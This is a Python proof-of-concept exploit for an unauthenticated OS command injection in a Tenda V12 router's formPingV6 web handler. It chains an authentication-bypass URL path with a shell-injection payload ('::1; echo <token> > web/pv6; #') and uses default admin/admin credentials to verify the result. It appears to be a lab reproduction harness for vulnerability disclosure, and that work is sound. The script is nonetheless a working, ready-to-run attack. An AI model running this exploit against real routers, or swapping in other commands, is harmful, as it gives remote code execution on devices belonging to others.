#!/usr/bin/env python3
"""VULN-v12-cmdi2-formpingv6 - Tenda V12 V56.1.1.11 /boaform/formPingV6 OS command injection.

Root cause (vendor /bin/boa, unmodified; formPingV6 @0x4b88f4):
  pingV6Addr = boaGetVar(req, "pingV6Addr", "")               ; no validation at all
  snprintf(buf, 0x200, "ping6 -c 4 %s > /tmp/ping6.tmp 2>&1", pingV6Addr)   ; 0x4b8b14
  va_cmd("/bin/sh", 2, 1, "-c", buf)                          ; 0x4b8b48
The user string lands in a shell command line passed to /bin/sh -c.  `;`, `&&`,
backticks and `$()` are all accepted.  No filtering anywhere before snprintf.

Reachability: the handler is registered with boaFormDefine as "formPingV6".  Boa
either requires an admin session (direct path /boaform/formPingV6 -> 302 login)
or, because of the auth_authorize prefix-boundary flaw (see
REPORT-VULN-v12-misc-authbypass.md), accepts the request unauthenticated when
the path is /boaform/adminX/boaform/admin/formPingV6: handleForm() uses
strstr(path, "/boaform/admin/") to take the handler name, so the handler runs
with no session at all.

Flow of this PoC (every request carries the X-Repro-Nonce header):
  0. logout to make sure the lab starts unauthenticated
  1. control A: unauth POST /boaform/formPingV6 with the injection payload
     -> 302 -> /admin/login.asp (static gate rejects before the handler)
  2. login admin/admin -> 301 /easySet.html
  3. pre-trigger: GET /pv6 does not contain this run's token
     (control A did not execute anything)
  4. logout -> 302 again
  5. trigger: unauth POST /boaform/adminX/boaform/admin/formPingV6 with
     pingV6Addr = "::1; echo <token> > web/pv6; #"
     -> 200 (the handler runs with no session; /bin/sh -c executes the echo)
  6. login -> GET /pv6 -> 200 and body contains this run's token
  7. logout -> unauthenticated state again (PoC is re-runnable on the same lab)

Usage:
    python3 poc/vuln-v12-cmdi2-formpingv6.py --target http://127.0.0.1:56826
    python3 poc/vuln-v12-cmdi2-formpingv6.py --target 127.0.0.1 --port 56826
"""
import argparse
import json
import os
import secrets
import socket
import sys
import traceback
import urllib.parse

DIRECT_PATH = "/boaform/formPingV6"
BYPASS_PATH = "/boaform/adminX/boaform/admin/formPingV6"
PROOF_URL = "/pv6"                     # URL path (webroot /home/httpd/web/pv6)
PROOF_REL = "web/pv6"                  # path relative to boa cwd (/home/httpd)
DEFAULT_USER = "admin"
DEFAULT_PASS = "admin"


def nonce():
    """Nonce of this verification run (set by repro-verify.sh / capture-pcap.sh)."""
    return os.environ.get("REPRO_NONCE", "").strip()


_TOKEN = None


def token():
    """Unique marker of this run: nonce + random suffix (so repeated runs with the
    same nonce still have a fresh pre-trigger control on the persistent lab)."""
    global _TOKEN
    if _TOKEN is None:
        base = nonce() or ("LOCAL-" + secrets.token_hex(4))
        _TOKEN = base + "-" + secrets.token_hex(4)
    return _TOKEN


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=10):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {"Host": "%s:%s" % (host, port), "Connection": "close"}
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    with socket.create_connection((host, port), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(req)
        data = b""
        while True:
            try:
                chunk = s.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
    return Resp(data)


def form_body(fields):
    return "&".join("%s=%s" % (urllib.parse.quote(str(k), safe=""),
                               urllib.parse.quote(str(v), safe=""))
                    for k, v in fields.items()).encode("latin1")


def post_form(host, port, path, fields):
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=form_body(fields))


def login(host, port, user, password):
    return post_form(host, port, "/boaform/admin/formLogin", {
        "save": "Login", "username": user, "password": password,
        "timezone": "0", "dst_enabled": "0", "submit-url": "/admin/login.asp"})


def logout(host, port):
    return post_form(host, port, "/boaform/admin/formLogout", {"save": "Logout"})


def get(host, port, path):
    return http_raw(host, port, "GET", path)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--user", default=DEFAULT_USER)
    ap.add_argument("--password", default=DEFAULT_PASS)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if args.target.startswith("http://") or args.target.startswith("https://"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if "/" in rest:
            rest = rest.split("/", 1)[0]
        if ":" in rest:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        else:
            host = rest
    elif port is None and args.target.count(":") == 1:
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    print("target=%s port=%d nonce=%s" % (host, port, nonce() or "<none>"))

    tok = token()
    print("token=%s" % tok)

    payload = "::1; echo %s > %s; #" % (tok, PROOF_REL)
    print("payload=%r" % payload)

    checks = Checks()

    # 0. start from the unauthenticated state (re-runnable on the same lab)
    logout(host, port)
    r = get(host, port, "/easySet.html")
    checks.add("setup: lab starts unauthenticated (GET /easySet.html -> 302 login)",
               r.status == 302 and "/admin/login.asp" in r.location,
               "status=%s location=%s" % (r.status, r.location))

    # 1. control A: the ordinary /boaform/formPingV6 route is gated before the handler
    r = post_form(host, port, DIRECT_PATH, {"pingV6Addr": payload})
    checks.add("control: unauth POST /boaform/formPingV6 -> 302 login (handler not reached)",
               r.status == 302 and "/admin/login.asp" in r.location,
               "status=%s location=%s body[:80]=%r" % (r.status, r.location, r.text(80)))

    # 2. login to read the webroot proof file
    r = login(host, port, args.user, args.password)
    checks.add("login %s/%s -> 301 /easySet.html" % (args.user, args.password),
               r.status == 301 and "/easySet.html" in r.location,
               "status=%s location=%s" % (r.status, r.location))

    # 3. pre-trigger: control A did not execute anything (token not in webroot)
    r = get(host, port, PROOF_URL)
    checks.add("pre-trigger: /pv6 does not contain this run's token",
               tok.encode() not in r.raw,
               "status=%s len=%d body[:80]=%r" % (r.status, len(r.body), r.text(80)))

    # 4. logout again -> unauthenticated
    logout(host, port)
    r = get(host, port, "/easySet.html")
    checks.add("logout restores 302 login state",
               r.status == 302 and "/admin/login.asp" in r.location,
               "status=%s location=%s" % (r.status, r.location))

    # 5. trigger: unauthenticated, through the auth_authorize prefix-boundary path
    r = post_form(host, port, BYPASS_PATH, {"pingV6Addr": payload})
    ran = r.status == 200 and "/admin/login.asp" not in r.location
    checks.add("trigger: unauth POST %s -> 200 (handler ran, no session)" % BYPASS_PATH,
               ran,
               "status=%s raw[:120]=%r" % (r.status, r.text(120)))

    # 6. evidence: the injected echo wrote this run's token into the webroot
    r = login(host, port, args.user, args.password)
    checks.add("re-login %s/%s -> 301 (proof readback only)" % (args.user, args.password),
               r.status == 301 and "/easySet.html" in r.location,
               "status=%s location=%s" % (r.status, r.location))
    r = get(host, port, PROOF_URL)
    ok_proof = r.status == 200 and tok.encode() in r.body
    checks.add("evidence: GET /pv6 -> 200 with token (va_cmd('/bin/sh -c ping6 ...') executed)",
               ok_proof,
               "status=%s body[:120]=%r" % (r.status, r.text(120)))

    # 7. cleanup: back to unauthenticated state
    logout(host, port)
    r = get(host, port, "/easySet.html")
    checks.add("cleanup: logout restores 302 login state",
               r.status == 302 and "/admin/login.asp" in r.location,
               "status=%s location=%s" % (r.status, r.location))

    ok = checks.all_ok
    if args.json:
        print(json.dumps({"checks": checks.items, "token": tok}, ensure_ascii=False, indent=2))
    evidence = (
        "unauth POST /boaform/formPingV6 -> 302 login (control, blocked); "
        "unauth POST %s (auth_authorize prefix-boundary path) with "
        "pingV6Addr='::1; echo <token> > web/pv6; #' -> 200 and the handler ran "
        "va_cmd('/bin/sh', '-c', 'ping6 -c 4 <input> > /tmp/ping6.tmp 2>&1') -> "
        "GET /pv6 200 token=%s; logout restores 302"
        % (BYPASS_PATH, tok))
    finish("PASS" if ok else "FAIL", evidence)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
